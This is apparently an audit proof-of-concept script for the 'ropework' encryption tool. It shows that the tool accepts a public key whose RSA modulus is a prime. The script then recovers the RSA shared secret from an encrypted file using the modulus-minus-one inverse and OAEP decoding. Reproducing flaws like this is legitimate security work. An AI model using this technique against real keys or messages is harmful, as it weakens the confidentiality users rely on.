#!/usr/bin/env python3
"""RW-AUDIT-05, RSA part: a public key whose RSA "modulus" is a prime is accepted, and the
RSA shared secret s3 in every stanza made for it can be read by anyone.

1. Make a throwaway key with `ropework keygen`, then replace the 384-byte RSA modulus in its
   public key with a 3072-bit prime (audit/fixtures/prime3072.hex), saved as a bare key.
2. `ropework encrypt --to weak.pub` accepts it.
3. From the encrypted file alone: d = 65537^-1 mod (p - 1), m = c3^d mod p, then undo OAEP
   (SHA-512, MGF1-SHA-512, empty label). A correct OAEP structure (label hash, 0x01
   separator, 32-byte message) only appears if the decryption is right.

Usage: python3 -I audit/poc/f05_rsa_prime_modulus.py [path/to/ropework]
"""
import hashlib
import os
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
BIN = sys.argv[1] if len(sys.argv) > 1 else os.path.join(HERE, "..", "..", "target", "release", "ropework")
PRIME = int(open(os.path.join(HERE, "..", "fixtures", "prime3072.hex")).read().strip(), 16)
RSA_AT = 1568 + 7237  # ML-KEM and HQC public keys come first (SPEC section 4)
CT_AT = 12 + 1568 + 14421  # prefix, signed, count, then ML-KEM and HQC ciphertexts


def mgf1(seed, length):
    out = b""
    counter = 0
    while len(out) < length:
        out += hashlib.sha512(seed + counter.to_bytes(4, "big")).digest()
        counter += 1
    return out[:length]


def oaep_decode(em):
    h = 64
    y, masked_seed, masked_db = em[0], em[1 : 1 + h], em[1 + h :]
    seed = bytes(a ^ b for a, b in zip(masked_seed, mgf1(masked_db, h)))
    db = bytes(a ^ b for a, b in zip(masked_db, mgf1(seed, len(masked_db))))
    lhash, rest = db[:h], db[h:]
    one = rest.index(b"\x01")
    assert y == 0, "leading byte"
    assert lhash == hashlib.sha512(b"").digest(), "label hash"
    assert set(rest[:one]) <= {0}, "padding"
    return rest[one + 1 :]


def main():
    with tempfile.TemporaryDirectory() as work:
        run = lambda *a: subprocess.run([BIN, *a], cwd=work, check=True, capture_output=True)  # noqa: E731
        run("keygen", "--out", "victim", "--no-passphrase")
        # The private key file holds the RSA key last; the public key is in the card. Take the
        # raw public key from a bare key: the card is "ROPEWPUB" 00 04 || len || name || 16 || pk.
        card = open(os.path.join(work, "victim.pub"), "rb").read()
        name_len = card[10]
        pk = bytearray(card[11 + name_len + 16 : 11 + name_len + 16 + 13912])
        pk[RSA_AT : RSA_AT + 384] = PRIME.to_bytes(384, "big")
        open(os.path.join(work, "weak.pub"), "wb").write(b"ROPEWPUB\x00\x03" + bytes(pk))
        open(os.path.join(work, "msg.txt"), "wb").write(b"secret for the victim")
        try:
            run("encrypt", "msg.txt", "--to", "weak.pub", "--out", "msg.rope")
        except subprocess.CalledProcessError:
            print("ropework encrypt refused the public key whose RSA modulus is a prime")
            print("RESULT: not reproduced")
            return
        print("ropework encrypt accepted a public key whose RSA modulus is a prime")

        file = open(os.path.join(work, "msg.rope"), "rb").read()
        c3 = int.from_bytes(file[CT_AT : CT_AT + 384], "big")
        d = pow(65537, -1, PRIME - 1)
        em = pow(c3, d, PRIME).to_bytes(384, "big")
        s3 = oaep_decode(em)
        assert len(s3) == 32
        print("recovered the stanza's RSA secret s3 from the file alone:", s3.hex())
        print("RESULT: VULNERABLE - RSA contributes nothing to this stanza")


if __name__ == "__main__":
    main()
